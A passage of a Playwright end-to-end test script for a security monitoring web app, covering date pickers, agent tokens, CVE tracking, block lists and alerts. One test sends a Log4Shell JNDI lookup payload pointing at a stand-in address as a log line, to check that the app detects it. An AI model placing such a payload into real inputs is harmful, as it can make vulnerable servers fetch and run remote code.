            check(not page.is_visible("#dp-pop"), "clicking outside closes the picker")
            page.click("#rep-from + .dp-btn")
            check(page.is_visible("#dp-pop") and page.locator('#dp-pop .dp-foot button:has-text("Clear")').count() == 0, "a required date has no Clear button")
            page.keyboard.press("Escape")
            # Reports still make a custom-period preview from the typed dates, and refuse bad ones.
            page.fill("#rep-from", "2026-13-45"); page.press("#rep-from", "Tab")
            page.fill("#rep-to", "2026-03-10")
            check(page.get_attribute("#rep-from", "aria-invalid") == "true", "an impossible date is flagged")
            page.click("#rep-preview-btn")
            page.wait_for_selector("#rep-msg:not([hidden])")
            check("YYYY-MM-DD" in page.inner_text("#rep-msg"), f"an invalid date stops the report with a plain message ({page.inner_text('#rep-msg')!r})")
            page.fill("#rep-from", "2026-03-12"); page.press("#rep-from", "Tab")
            page.click("#rep-preview-btn")
            page.wait_for_selector("#rep-msg:has-text('before')")
            check(True, "an end date before the start is refused")
            page.fill("#rep-from", "2026-03-01"); page.press("#rep-from", "Tab")
            page.click("#rep-preview-btn")
            page.wait_for_selector("#rep-preview:not([hidden])")
            check(True, "a report previews from a custom period made with the date fields")
            # Database date range: optional, so the picker has Clear; a pick runs the search.
            page.goto(url + "#/database")
            page.wait_for_selector("#from")
            page.click('[data-picker="from"]')
            check(page.is_visible("#dp-pop") and page.locator('#dp-pop .dp-foot button:has-text("Clear")').count() == 1, "the Database From date opens the picker, with Today and Clear")
            page.locator("#dp-pop .dp-day:not(.out)").nth(2).click()
            check(re.fullmatch(r"\d\d/\d\d/\d\d", page.input_value("#from")) is not None, f"a picked day fills the Database field as mm/dd/yy ({page.input_value('#from')})")
            page.click('[data-picker="from"]'); page.click('#dp-pop .dp-foot button:has-text("Clear")')
            check(page.input_value("#from") == "" and not page.is_visible("#dp-pop"), "Clear empties the Database date")
            page.fill("#from", "99/99/99"); page.press("#from", "Enter")
            page.wait_for_selector('#from[aria-invalid="true"]')
            check(True, "an impossible Database date is refused")
            page.fill("#from", ""); page.press("#from", "Enter")
            # The picker draws above a modal dialog (it sits in the dialog, in the top layer), and Escape closes it without closing the dialog.
            page.evaluate("""() => { const d = document.createElement('dialog'); d.id = 'dp-test-dlg'; const i = document.createElement('input'); i.id = 'dp-test-in'; i.className = 'input';
              d.append(i); document.body.append(d); attachDatePicker(i, { optional: true }); d.showModal(); }""")
            page.click("#dp-test-in + .dp-btn")
            page.wait_for_selector("#dp-pop .dp-day")
            check(page.evaluate("""() => { const p = document.getElementById('dp-pop'), r = p.getBoundingClientRect();
              const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2); return !!hit && p.contains(hit) && p.matches(':popover-open'); }"""),
                  "the picker is on top of a modal dialog")
            page.keyboard.press("Escape")
            check(not page.is_visible("#dp-pop") and page.evaluate("document.getElementById('dp-test-dlg').open"), "Escape closes the picker but not the dialog")
            page.click("#dp-test-in + .dp-btn")
            page.locator("#dp-pop .dp-day:not(.out)").nth(0).click()
            check(re.fullmatch(r"\d{4}-\d{2}-01", page.input_value("#dp-test-in")) is not None, "a day can be picked inside a modal dialog")
            page.evaluate("document.getElementById('dp-test-dlg').close(); document.getElementById('dp-test-dlg').remove()")

            # An AI agent token: make it on the Integrations page, see it once, and
            # connect to /mcp with it as an analyst.
            page.goto(url + "#/integrations")
            page.wait_for_selector("#int-mcp .integ-toggle")
            check(page.locator("#int-ai, #int-aialerts").count() == 0 and page.locator('#view-integrations a[href="#/agents"]').count() == 1,
                  "the AI cards have moved off Integrations, which points to the Agents page")
            check(page.inner_text("#int-mcp-title") == "Agent access (MCP)", "the MCP card is called Agent access (MCP)")
            # The Agents page: workers, tasks, and config (budget, prices, masking).
            page.click('a[data-nav="agents"]')
            page.wait_for_selector("#view-agents:not([hidden]) #ag-workers-body tr")
            check(page.get_attribute('a[data-nav="agents"]', "aria-current") == "page", "Agents is in the sidebar and marked as the current page")
            check("No workers yet" in page.inner_text("#ag-workers-body"), "with no workers the table says how to start")
            page.click("#atab-tasks")
            page.wait_for_selector("#ag-tasks .ag-task")
            check(page.locator("#ag-tasks .ag-task").count() == 3 and page.locator("#ag-tasks .ag-state.no_worker").count() == 3,
                  "three tasks, none with a worker yet")
            check(page.locator('#ag-tasks button:text-is("Look now")').is_disabled(), "Alert suggestions can't look without a worker")
            page.click("#atab-workers")
            # Ollama at a port nothing listens on, so the worker made here never reaches (or
            # downloads a model into) an Ollama running on this machine.
            page.fill("#ag-ollama", f"http://127.0.0.1:{free_port()}")
            page.click('#ag-svc-form button[type="submit"]')
            page.wait_for_selector("#agents-msg.ok")
            check("can't be reached" in page.inner_text("#ag-ollama-state"), "the Ollama address is saved and checked")
            page.click("#ag-add")
            page.wait_for_selector("#dlg-worker[open]")
            check(page.input_value("#w-provider") == "local" and not page.is_checked("#w-scramble"), "a new worker starts on this server, not scrambled")
            page.select_option("#w-provider", "openrouter")
            check(page.is_visible("#w-key") and page.is_checked("#w-scramble") and page.inner_text("#w-privacy") != "", "a cloud worker asks for a key and scrambles by default")
            page.select_option("#w-provider", "local")
            page.fill("#w-name", "Local")
            page.click("#w-save")
            page.wait_for_selector("#dlg-worker[open]", state="detached")
            page.wait_for_selector('#ag-workers-body b:text-is("Local")')
            check("Parser drafting" in page.inner_text("#ag-workers-body"), "a first worker takes every task")
            page.click("#atab-tasks")
            page.wait_for_selector("#ag-t-worker-parser")
            check(page.input_value("#ag-t-worker-explain") != "0", "the explainer has the new worker")
            page.select_option("#ag-t-worker-explain", "0")
            page.wait_for_selector("#ag-tasks .ag-state.no_worker")
            check(page.locator("#ag-tasks .ag-state.no_worker").count() == 1, "a task's worker can be taken away")
            page.click("#atab-config")
            page.wait_for_selector("#ag-b-for option", state="attached")
            page.select_option("#ag-b-for", "task:parser")
            page.fill("#ag-b-amount", "5")
            # The page reloads every few seconds while a worker isn't ready; a reload just before Add mustn't change the choice.
            page.evaluate("() => { document.activeElement.blur(); return loadAgents(); }")
            check(page.input_value("#ag-b-for") == "task:parser", "a reload keeps what the budget is for")
            page.click('#ag-budget-form button[type="submit"]')
            page.wait_for_selector('#ag-budgets-body td:text-is("Task: Parser drafting")')
            check("$5.00 a month" in page.inner_text("#ag-budgets-body"), "a budget is added")
            page.fill("#ag-p-model", "claude-haiku-4-5"); page.fill("#ag-p-in", "1"); page.fill("#ag-p-out", "5")
            page.click('#ag-price-form button[type="submit"]')
            page.wait_for_selector('#ag-prices-body td:text-is("claude-haiku-4-5")')
            page.click('#ag-m-ip button[data-v="subnet"]')
            page.click('#ag-m-users button[data-v="on"]')
            page.evaluate("() => loadAgents()")
            check(page.get_attribute('#ag-m-ip button[data-v="subnet"]', "aria-pressed") == "true", "a reload keeps masking choices that aren't saved yet")
            page.click("#ag-m-save")
            page.wait_for_selector("#agents-msg.ok")
            page.reload()
            page.wait_for_selector('#ag-m-ip button[data-v="subnet"][aria-pressed="true"]')
            check(page.get_attribute('#ag-m-users button[data-v="on"]', "aria-pressed") == "true", "masking choices are saved")
            page.goto(url + "#/integrations")
            page.wait_for_selector("#int-mcp .integ-toggle")
            check(page.locator("#int-threatfeeds").count() == 0, "Threat feeds is no longer an integration")
            # The Intel page: pick threat feeds, and keep lists of friendly addresses.
            page.click('a[data-nav="intel"]')
            page.wait_for_selector("#tf-list input")
            check(page.locator("#tf-list input").count() >= 4 and page.locator("#tf-list input:checked").count() == 0, "Intel lists the threat feeds on offer, none chosen")
            page.check("#tf-feodo")
            page.click("#tf-save")
            page.wait_for_selector("#tf-msg:not([hidden])")
            check("Saved" in page.inner_text("#tf-msg") and page.is_checked("#tf-feodo"), "choosing a threat feed saves it")
            time.sleep(3.5)  # the list is drawn again while a download is pending; an unsaved tick must survive that
            page.uncheck("#tf-feodo")
            page.click("#tf-save")
            page.wait_for_selector('#tf-msg:has-text("No feeds")')
            check(page.is_hidden("#fr-name") and page.get_attribute("#itab-feeds", "aria-selected") == "true", "Intel opens on Threat Feeds")
            page.click("#itab-friendlies")
            page.wait_for_selector("#fr-name")
            check(page.is_hidden("#tf-list") and "/intel/friendlies" in page.url, "the Friendlies tab shows its own page")
            page.fill("#fr-name", "Office")
            page.fill("#fr-desc", "HQ")
            page.click('#fr-new button[type="submit"]')
            page.wait_for_selector(".fr-list")
            page.fill('.fr-list textarea', "203.0.113.7, 198.51.100.9/24 nonsense")
            page.click(".fr-list .fr-add button")
            page.wait_for_selector(".fr-list .notice:not([hidden])")
            check("aren't IP addresses" in page.inner_text(".fr-list .notice") and page.locator(".fr-entries li").count() == 0, "a bad entry is refused and nothing is added")
            page.fill('.fr-list textarea', "203.0.113.7, 198.51.100.9/24")
            page.click(".fr-list .fr-add button")
            page.wait_for_selector(".fr-entries li")
            texts = page.locator(".fr-entries li .mono").all_inner_texts()
            check(sorted(texts) == ["198.51.100.0/24", "203.0.113.7"], f"addresses and ranges are listed as entered, normalized ({texts})")
            page.click('.fr-entries li button[aria-label="Remove 203.0.113.7"]')
            page.wait_for_selector(".fr-entries li:nth-child(1):last-child")
            page.click(".fr-list .btn-danger")
            page.click("#c-ok")
            page.wait_for_selector(".fr-list", state="detached")
            check(True, "a friendly list can be deleted")
            page.click("#itab-cve")
            page.wait_for_selector("#ipane-cve:not([hidden])")
            check("/intel/cve" in page.url, "the CVE List tab has its own address")
            page.locator("#cve-cat-title", has_text="Catalog (3)").wait_for(timeout=20000)
            ids = page.locator("#cve-all .cve-id").all_inner_texts()
            check(ids == ["CVE-2021-44228", "CVE-2014-6271", "CVE-2017-9841"], f"the catalog downloads on its own and is ranked by EPSS ({ids})")
            check(page.is_checked("#cve-on") and "catalog 2026.12.10" in page.inner_text("#cve-status"), "daily downloads are on by default and the status says what was downloaded")
            first = page.locator("#cve-all .cve-card").first
            check("EPSS 99.9%" in first.inner_text() and "Used in ransomware" in first.inner_text(), "a card shows the EPSS score and ransomware use")
            # An attack in the logs shows up as an attempt, with an alert.
            origin = url.rstrip("/")
            r = page.request.post(url + "api/v1/logs?source=nginx", headers={"Origin": origin, "Content-Type": "text/plain"},
                                  data='203.0.113.99 - - [10/Dec/2026:10:00:00 +0000] "GET /?x=${jndi:ldap://203.0.113.99:1389/a} HTTP/1.1" 404 0 "-" "curl"\n')
            check(r.status in (200, 202), f"an exploit attempt is sent as a log line ({r.status})")
            seen = page.locator("#cve-seen .cve-card")
            for _ in range(30):
                page.click("#itab-feeds"); page.click("#itab-cve")
                page.locator("#cve-cat-title", has_text="Catalog").wait_for()
                if seen.count():
                    break
                time.sleep(1)
            check(seen.count() == 1 and "CVE-2021-44228" in seen.first.inner_text() and "Attempted once" in seen.first.inner_text()
                  and "203.0.113.99" in seen.first.inner_text(), "the attempt is listed under Attempted here, with where it came from")
            seen.first.get_by_role("button", name="NVD Fetch").click()
            seen.first.get_by_text("Open in NVD").wait_for()
            check("CVSS 3.1: 10.0 Critical" in seen.first.inner_text() and "CWE-502" in seen.first.inner_text(), "NVD Fetch shows the CVSS score and weakness")
            seen.first.get_by_role("button", name="Fetch OSV").click()
            seen.first.get_by_text("Open in OSV").wait_for()
            check("fixed in 2.15.0" in seen.first.inner_text() and "GHSA-jfh8-c2jp-5v3q" in seen.first.inner_text(), "Fetch OSV shows the affected packages and other names")
            bash = page.locator("#cve-all .cve-card", has_text="CVE-2014-6271")
            bash.get_by_role("button", name="Fetch OSV").click()
            bash.locator(".cve-err").wait_for()
            check("OSV has no record" in bash.inner_text(), "a CVE OSV doesn't know says so")
            errors[:] = [e for e in errors if "status of 404" not in e]  # that lookup's 404 is logged to the console
            page.click("#itab-feeds"); page.click("#itab-cve")
            page.locator("#cve-seen .cve-card", has_text="Open in NVD").wait_for()
            check(True, "fetched details are kept")
            page.fill("#cve-q", "phpunit")
            page.locator("#cve-cat-title", has_text="Catalog (1)").wait_for()
            check(page.locator("#cve-all .cve-id").all_inner_texts() == ["CVE-2017-9841"], "the catalog search finds by product")
            page.fill("#cve-q", "")
            page.locator("#cve-seen .cve-card").first.get_by_role("link", name="Search events").click()
            page.wait_for_selector("tr.ev")
            check(page.input_value("#q") == "cve=CVE-2021-44228" and page.locator("tr.ev").count() == 1
                  and "Exploit attempt" in page.locator("tr.ev").first.inner_text(), "Search events finds the attempt, marked Exploit attempt")
            alert = None
            for _ in range(30):
                body = page.request.get(url + "api/v1/alerts?status=open").json()
                alert = next((a for a in body.get("alerts", []) if a.get("rule_name") == "Exploit attempt on a known exploited vulnerability"), None)
                if alert:
                    break
                time.sleep(1)
            check(alert is not None and alert.get("group_value") == "203.0.113.99", "the built-in rule raises an alert for the attacking address")

            # Block lists: a dynamic list struck by an alert rule and by hand, a manual list, the feed URLs a
            # firewall polls, unblock, forget and pin, the address menu and IP Report, and blocked=true.
            page.goto(url + "#/intel/blocklists")
            page.wait_for_selector("#bl-name")
            check(page.get_attribute("#itab-blocklists", "aria-selected") == "true", "the Block lists tab has its own address")
            feeds = {}
            for nm, kind in (("Edge firewall", "dynamic"), ("Pinned", "manual")):
                page.fill("#bl-name", nm)
                page.select_option("#bl-kind", kind)
                page.click('#bl-new button[type="submit"]')
                page.locator("#bl-url-title", has_text=nm).wait_for()
                feeds[nm] = page.input_value("#bl-url-text")
                page.click("#bl-url-done")
                page.wait_for_selector(f'.bl-list[data-list="{nm}"]')
            check(all(re.search(r"/api/v1/blocklist/bl_[A-Za-z0-9_-]{43}\.txt$", u) for u in feeds.values()), f"a new list shows its feed URL once ({list(feeds.values())[0][-60:]})")
            r = page.request.get(feeds["Edge firewall"])
            check(r.status == 200 and r.text() == "" and r.headers.get("content-type", "").startswith("text/plain"), "an empty list's feed is empty plain text")
            check(page.request.get(url + "api/v1/blocklist/bl_" + "A" * 43 + ".txt").status == 404, "an unknown feed token is a 404")
            # A rule that strikes the address it is counted for.
            page.goto(url + "#/alerts?tab=rules")
            page.wait_for_selector("#rules-body tr")
            page.click("#add-rule")
            page.wait_for_selector("#dlg-rule[open]")
            page.wait_for_selector('#r-block option:has-text("Edge firewall")', state="attached")
            check(page.is_visible("#r-block") and page.locator('#r-block option:has-text("Pinned")').count() == 0,
                  "a rule counted for each source IP offers the dynamic block lists")
            page.select_option("#r-group", "user")
            check(not page.is_visible("#r-block"), "a rule counted for each user doesn't offer a block list")
            page.select_option("#r-group", "src_ip")
            page.fill("#r-name", "Block test probe")
            page.select_option("#r-severity", "4")
            page.fill("#r-query", "blocktestprobe")
            page.fill("#r-threshold", "1")
            page.select_option("#r-block", value=page.eval_on_selector("#r-block", 'el => [...el.options].find((o) => o.text.startsWith("Edge firewall")).value'))
            page.click("#r-save")
            row = page.locator("#rules-body tr", has_text="Block test probe")
            row.wait_for()
            check("strikes the address on the block list Edge firewall" in row.inner_text(), "the rule list says the rule strikes the block list")
            r = page.request.post(url + "api/v1/logs?source=nginx", headers={"Origin": origin, "Content-Type": "text/plain"},
                                  data='203.0.113.45 - - [10/Dec/2026:10:00:00 +0000] "GET /blocktestprobe HTTP/1.1" 404 0 "-" "curl"\n')
            check(r.status in (200, 202), f"a probe is sent as a log line ({r.status})")
            alert = None
            for _ in range(40):
                body = page.request.get(url + "api/v1/alerts?status=open").json()
                alert = next((a for a in body.get("alerts", []) if a.get("rule_name") == "Block test probe"), None)
                if alert and alert.get("block_outcome"):
                    break
                time.sleep(1)
            outcome = (alert or {}).get("block_outcome", "")
            check(outcome.startswith("Blocked 203.0.113.45 on Edge firewall: level 1, until "), f"the alert strikes its address on the list ({outcome!r})")
            page.goto(url + "#/alerts")
            page.locator("#alerts-body tr", has_text="Block test probe").first.click()
            page.wait_for_selector("#dlg-alert[open]")
            check("Blocked 203.0.113.45 on Edge firewall" in page.inner_text("#alert-pop"), "the alert's popup says what was blocked")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-alert", state="hidden")
            # By hand: block another address, with a note.
            page.goto(url + "#/intel/blocklists")
            edge = page.locator('.bl-list[data-list="Edge firewall"]')
            edge.locator('tr[data-value="203.0.113.45"]').wait_for()
            check("Blocked" in edge.locator('tr[data-value="203.0.113.45"]').inner_text() and edge.locator('tr[data-value="203.0.113.45"] td').nth(1).inner_text() == "1",
                  "the struck address is listed at level 1, blocked")
            edge.locator(".fr-add input").first.fill("198.51.100.66")
            edge.locator(".fr-add input").nth(1).fill("seen scanning")
            edge.locator(".fr-add button").click()
            edge = page.locator('.bl-list[data-list="Edge firewall"]')
            edge.locator('tr[data-value="198.51.100.66"]').wait_for()
            row66 = edge.locator('tr[data-value="198.51.100.66"]')
            check("Blocked until" in row66.inner_text().replace("\n", " ") and row66.locator("td").nth(1).inner_text() == "1", "blocking by hand lists the address at level 1 with its end")
            row66.locator("summary").click()
            check("by admin" in row66.inner_text() and "seen scanning" in row66.inner_text(), "the strike history shows who blocked it and why")
            edge.locator(".fr-add input").first.fill("10.1.2.3")
            edge.locator(".fr-add button").click()
            edge.locator(".notice.bad").wait_for()
            check("private or reserved" in edge.locator(".notice.bad").inner_text(), "a private address is refused with the reason")
            errors[:] = [e for e in errors if "status of 409" not in e]  # the refusal is logged to the console
            lines = sorted(page.request.get(feeds["Edge firewall"]).text().split())
            check(lines == ["198.51.100.66", "203.0.113.45"], f"the feed serves the blocked addresses, one per line ({lines})")
            edge = page.locator('.bl-list[data-list="Edge firewall"]')
            check("Last fetched" in edge.locator(".bl-meta").inner_text() and "127.0.0.1" in edge.locator(".bl-meta").inner_text(), "the list shows when and from where it was last fetched")
            # Unblock keeps the level; forget drops it.
            edge.locator('tr[data-value="198.51.100.66"]').get_by_role("button", name="Unblock").click()
            edge = page.locator('.bl-list[data-list="Edge firewall"]')
            edge.locator('tr[data-value="198.51.100.66"]:has-text("Not blocked since")').wait_for()
            check(page.request.get(feeds["Edge firewall"]).text().split() == ["203.0.113.45"], "an unblocked address leaves the feed")
            edge.locator('tr[data-value="198.51.100.66"]').get_by_role("button", name="Forget").click()
            page.locator('.bl-list[data-list="Edge firewall"] tr[data-value="198.51.100.66"]').wait_for(state="detached")
            check(True, "a forgotten address leaves the list")
            # blocked=true finds the blocked address's events.
            page.goto(url + "#/database?q=" + urllib.parse.quote("blocked=true"))
            ips = set()
            for _ in range(50):
                page.wait_for_selector("tr.ev")  # the earlier results stay up until the new ones arrive
                rows = page.locator("tr.ev").all_inner_texts()
                if rows and all("203.0.113.45" in t for t in rows):
                    break
                time.sleep(0.2)
            check(page.input_value("#q") == "blocked=true" and rows and all("203.0.113.45" in t for t in rows),
                  f"blocked=true finds the blocked address's events ({len(rows)} rows)")
            # The address menu and IP Report show where it stands, with Unblock for admins.
            page.locator("tr.ev a.ip-link", has_text="203.0.113.45").first.click(button="right")
            page.locator(".ctx-menu .ctx-block").first.wait_for()
            menu = page.inner_text(".ctx-menu")
            check("Edge firewall: level 1, blocked until" in menu and page.locator('.ctx-menu button:has-text("Unblock on Edge firewall")').count() == 1,
                  "the address menu shows the block and offers Unblock")
            page.keyboard.press("Escape")
            page.goto(url + "#/ip-report?ip=203.0.113.45")
            page.locator("#ipr-block .bl-status-row").first.wait_for()
            check("Edge firewall: level 1, blocked until" in page.inner_text("#ipr-block"), "the IP Report shows the block")
            page.locator("#ipr-block").get_by_role("button", name="Unblock").click()
            page.locator("#ipr-block .bl-status-row", has_text="Not blocked").wait_for()
            check("last blocked until" in page.inner_text("#ipr-block") and page.locator("#ipr-block").get_by_role("button", name="Unblock").count() == 0,
                  "Unblock on the IP Report ends the block and keeps the level")
            # Pin it to the manual list: it moves there and stays blocked.
            page.goto(url + "#/intel/blocklists")
            edge = page.locator('.bl-list[data-list="Edge firewall"]')
            edge.locator('tr[data-value="203.0.113.45"]').wait_for()
            edge.locator('tr[data-value="203.0.113.45"] select').select_option(label="Pinned")
            edge.locator('tr[data-value="203.0.113.45"]').get_by_role("button", name="Pin").click()
            page.locator('.bl-list[data-list="Edge firewall"] tr[data-value="203.0.113.45"]').wait_for(state="detached")
            pinned = page.locator('.bl-list[data-list="Pinned"]')
            pinned.locator("tr", has_text="203.0.113.45").wait_for()
            check("Pinned from Edge firewall" in pinned.inner_text(), "pinning moves the address to the manual list with a note")
            pinned.locator("textarea").fill("192.0.2.0/24\n198.51.100.70")
            pinned.locator(".fr-add input").fill("known scanners")
            pinned.locator(".fr-add button").click()
            page.locator('.bl-list[data-list="Pinned"] tr', has_text="192.0.2.0/24").wait_for()
            lines = sorted(page.request.get(feeds["Pinned"]).text().split())
            check(lines == ["192.0.2.0/24", "198.51.100.70", "203.0.113.45"], f"the manual list's feed serves addresses and ranges ({lines})")
            page.goto(url + "#/ip-report?ip=192.0.2.9")
            page.locator("#ipr-block .bl-status-row").first.wait_for()
            check("Pinned: blocked (in 192.0.2.0/24)" in page.inner_text("#ipr-block"), "the IP Report shows an address blocked by a range")
            # A new URL ends the old one.
            page.goto(url + "#/intel/blocklists")
            page.locator('.bl-list[data-list="Pinned"]').get_by_role("button", name="New URL").click()
            page.click("#c-ok")
            page.wait_for_selector("#bl-url:not([hidden])")
            new_url = page.input_value("#bl-url-text")
            check(new_url != feeds["Pinned"] and page.request.get(feeds["Pinned"]).status == 404 and page.request.get(new_url).status == 200,
                  "a new URL works and the old one stops")
            page.click("#bl-url-done")
            # Leave nothing behind for the later checks: the rule and both lists go.
            page.goto(url + "#/alerts?tab=rules")
            page.locator("#rules-body tr", has_text="Block test probe").get_by_role("button", name="Delete").click()
            page.click("#c-ok")
            page.locator("#rules-body tr", has_text="Block test probe").wait_for(state="detached")
            page.goto(url + "#/intel/blocklists")
            for nm in ("Edge firewall", "Pinned"):
                page.locator(f'.bl-list[data-list="{nm}"]').get_by_role("button", name="Delete list").click()
                page.click("#c-ok")
                page.wait_for_selector(f'.bl-list[data-list="{nm}"]', state="detached")
            check(page.request.get(new_url).status == 404, "a deleted list's URL is gone")
            page.goto(url + "#/integrations")
            page.wait_for_selector("#int-mcp .integ-toggle")
            # Slack and Teams: off until an address is saved; a wrong address is refused with a reason.
            for kind, bad in (("slack", "https://example.com/hook"), ("teams", "https://hooks.slack.com/services/T/B/x")):
                page.wait_for_selector(f"#int-{kind} .integ-toggle")
                check(page.is_disabled(f"#int-{kind} .integ-switch input"), f"{kind} can't be switched on without an address")
                page.click(f"#int-{kind} .integ-toggle")
                page.fill(f"#chat-{kind}-hook", bad)
                page.click(f'#chat-{kind}-form button[type="submit"]')
                page.wait_for_selector(f"#chat-{kind}-msg:not([hidden])")
                check("look like" in page.inner_text(f"#chat-{kind}-msg"), f"a wrong {kind} address is refused ({page.inner_text(f'#chat-{kind}-msg')[:60]})")
            page.click("#int-mcp .integ-toggle")
            page.fill("#mcp-name", "e2e agent")
            page.select_option("#mcp-level", "analyst")
            page.click("#mcp-create")
            page.wait_for_selector("#dlg-agent[open]")
            agent_token = page.input_value("#ag-token")
            page.click('#ag-tabs button[data-agent="claude"]')
            command = page.inner_text("#ag-code-0")
            check(agent_token.startswith("slmcp_") and "claude mcp add --transport http siemlite" in command and agent_token in command,
                  "a new agent token is shown with a ready-to-run command")
            page.click('#ag-tabs button[data-agent="gemini"]')
            gemini = page.inner_text("#ag-code-0") + page.inner_text("#ag-code-1")
            page.click('#ag-tabs button[data-agent="opencode"]')
            opencode = page.inner_text("#ag-code-0")
            check("gemini mcp add --transport http" in gemini and '"httpUrl"' in gemini and agent_token in gemini,
                  "the dialog has the Gemini CLI command and settings.json")
            check('"type": "remote"' in opencode and '"mcp"' in opencode and agent_token in opencode, "the dialog has the OpenCode config")
            page.click("#dlg-agent .btn-primary")
            page.locator("#mcp-body tr", has_text="e2e agent").wait_for()
            check("Analyst" in page.locator("#mcp-body tr", has_text="e2e agent").inner_text(), "the token is listed with its level")
            # An admin can change a token's level after it is made; raising it to Admin asks first.
            lvl = page.locator("#mcp-body tr", has_text="e2e agent").locator("select")
            check(lvl.input_value() == "analyst", "the level is a selector showing the token's level")
            lvl.select_option("read")
            page.wait_for_selector("#mcp-msg:has-text('is now Read-only')")
            page.wait_for_timeout(500)  # the list is read again from the server
            check(page.locator("#mcp-body tr", has_text="e2e agent").locator("select").input_value() == "read", "a changed level is kept")
            page.locator("#mcp-body tr", has_text="e2e agent").locator("select").select_option("admin")
            page.wait_for_selector("#dlg-confirm[open]")
            check("Admin" in page.inner_text("#c-title"), "raising a token to Admin asks first")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-confirm", state="hidden")
            page.wait_for_timeout(300)
            check(page.locator("#mcp-body tr", has_text="e2e agent").locator("select").input_value() == "read", "refusing leaves the level as it was")
            page.locator("#mcp-body tr", has_text="e2e agent").locator("select").select_option("analyst")
            page.wait_for_selector("#mcp-msg:has-text('is now Analyst')")
            # Integrations are listed by state: the agent card has a token, so it is installed and on.
            check(page.is_visible("#int-mcp"), "a card stays on screen while its settings are open after it moves")
            page.goto(url + "#/integrations/active")
            page.wait_for_selector("#gtab-active[aria-selected=true]")
            page.wait_for_selector("#int-mcp:not([hidden])")
            check(page.is_visible("#int-mcp") and page.is_hidden("#int-email") and page.is_hidden("#int-slack"), "Active lists only what is installed and on")
            page.goto(url + "#/integrations/deactivated")
            page.wait_for_selector("#gtab-deactivated[aria-selected=true]")
            page.wait_for_selector("#int-empty:not([hidden])")
            check(page.is_hidden("#int-mcp") and "Nothing is turned off" in page.inner_text("#int-empty"), "Deactivated is empty until one is turned off")
            page.click("#gtab-discover")
            page.wait_for_selector("#int-search")
            check(page.is_visible("#int-email") and page.is_hidden("#int-mcp") and page.inner_text("#int-email .integ-toggle") == "Install",
                  "Discover lists what isn't installed, each with an Install button")
            page.fill("#int-search", "slack")
            check(page.is_visible("#int-slack") and page.is_hidden("#int-email") and page.is_hidden("#int-teams"), "the Discover search narrows the list")
            page.fill("#int-search", "zzzz")
            check("No integration matches" in page.inner_text("#int-empty"), "a search with no match says so")
            page.goto(url + "#/integrations/active")
            page.wait_for_selector("#int-mcp:not([hidden])")
            if page.is_hidden("#mcp-body"):
                page.click("#int-mcp .integ-toggle")
            import json as _json, ssl as _ssl, urllib.request as _rq
            def mcp_call(method, params=None):
                body = _json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params or {}}).encode()
                req = _rq.Request(url.rstrip("/") + "/mcp", data=body, headers={"Authorization": "Bearer " + agent_token, "Content-Type": "application/json"})
                return _json.load(_rq.urlopen(req, context=_ssl._create_unverified_context()))
            tool_names = [t["name"] for t in mcp_call("tools/list")["result"]["tools"]]
            check("search_events" in tool_names and "set_alert_status" in tool_names and "create_source" not in tool_names,
                  "an analyst token lists the analyst tools and not the admin ones")
            found = mcp_call("tools/call", {"name": "search_events", "arguments": {"q": "failed", "limit": 3}})["result"]
            check(not found["isError"] and "events" in found["content"][0]["text"], "an agent can search events through /mcp")
            raised = mcp_call("tools/call", {"name": "create_alert", "arguments": {"title": "E2E agent finding", "severity": 4, "group_by": "src_ip",
                                                                                  "group_value": "10.2.3.4", "note": "found by the e2e agent"}})["result"]
            check("create_alert" in tool_names and not raised["isError"], "an analyst token can raise an alert through /mcp")
            page.locator("#mcp-body tr", has_text="e2e agent").get_by_role("button", name="Remove").click()
            page.click("#c-ok")
            page.locator("#mcp-body tr", has_text="e2e agent").wait_for(state="detached")
            try:
                mcp_call("tools/list")
                refused = False
            except Exception:
                refused = True
            check(refused, "a removed token is refused")

            # Acknowledge and close an alert.
            page.goto(url + "#/alerts")
            page.wait_for_selector("#alerts-body tr")
            agent_row = page.locator("#alerts-body tr", has_text="E2E agent finding")
            check(agent_row.count() == 1 and "found by the e2e agent" not in agent_row.inner_text() and "10.2.3.4" in agent_row.inner_text(),
                  "an alert row shows only its title, not its note")
            check(page.locator("#alerts-body tr").first.locator("td").count() == 1 and page.locator(".alerts-table th").count() == 1,
                  "the alert list has one column")
            agent_row.click()
            page.wait_for_selector("#dlg-alert[open]")
            pop = page.inner_text("#alert-pop")
            check("found by the e2e agent" in pop and "First seen" in pop and "Nobody has acknowledged or closed this alert." in pop,
                  "clicking an alert opens it in full, with its description")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-alert", state="hidden")

            # Acknowledge from the popup, with a reason (optional), and see who did it.
            before = page.locator("#alerts-body tr").count()
            page.locator("#alerts-body tr").first.click()
            page.wait_for_selector("#dlg-alert[open]")
            page.get_by_role("button", name="Acknowledge", exact=True).click()
            page.wait_for_selector("#dlg-close-alert[open]")
            check(not page.is_disabled("#close-alert-ok") and page.inner_text("#close-alert-ok") == "Acknowledge",
                  "a reason is optional when acknowledging")
            page.fill("#close-alert-note", "Looking into it now")
            page.click("#close-alert-ok")
            page.locator("#alert-pop .action-acknowledged").wait_for()
            pop = page.inner_text("#alert-pop")
            check("Acknowledged by admin" in pop and "Looking into it now" in pop,
                  "the popup shows who acknowledged the alert, when, and why")
            page.click("#alert-pop .dialog-actions .btn-primary")
            # (Not wait_for_function: its predicate is eval'd in the page, which
            # the Content-Security-Policy forbids. Wait for the last row to go.)
            page.locator("#alerts-body tr").nth(before - 1).wait_for(state="detached")
            check(True, "acknowledging moves an alert off the Open tab")

            # Closing asks why: the button stays disabled until a note is typed, Enter adds a line, and the note is shown.
            before = page.locator("#alerts-body tr").count()
            page.locator("#alerts-body tr").first.click()
            page.wait_for_selector("#dlg-alert[open]")
            page.get_by_role("button", name="Close alert", exact=True).click()
            page.wait_for_selector("#dlg-close-alert[open]")
            check(page.is_disabled("#close-alert-ok"), "the close dialog's Close alert button is disabled without a note")
            page.fill("#close-alert-note", "  ")
            check(page.is_disabled("#close-alert-ok"), "a blank note doesn't enable Close alert")
            page.fill("#close-alert-note", "Known test traffic")
            page.press("#close-alert-note", "Enter")
            check(page.is_visible("#dlg-close-alert") and "\n" in page.input_value("#close-alert-note"), "Enter in the note adds a line instead of closing")
            check(not page.is_disabled("#close-alert-ok"), "a note enables Close alert")
            page.click("#close-alert-ok")
            page.locator("#alert-pop .action-closed").wait_for()
            page.click("#alert-pop .dialog-actions .btn-primary")
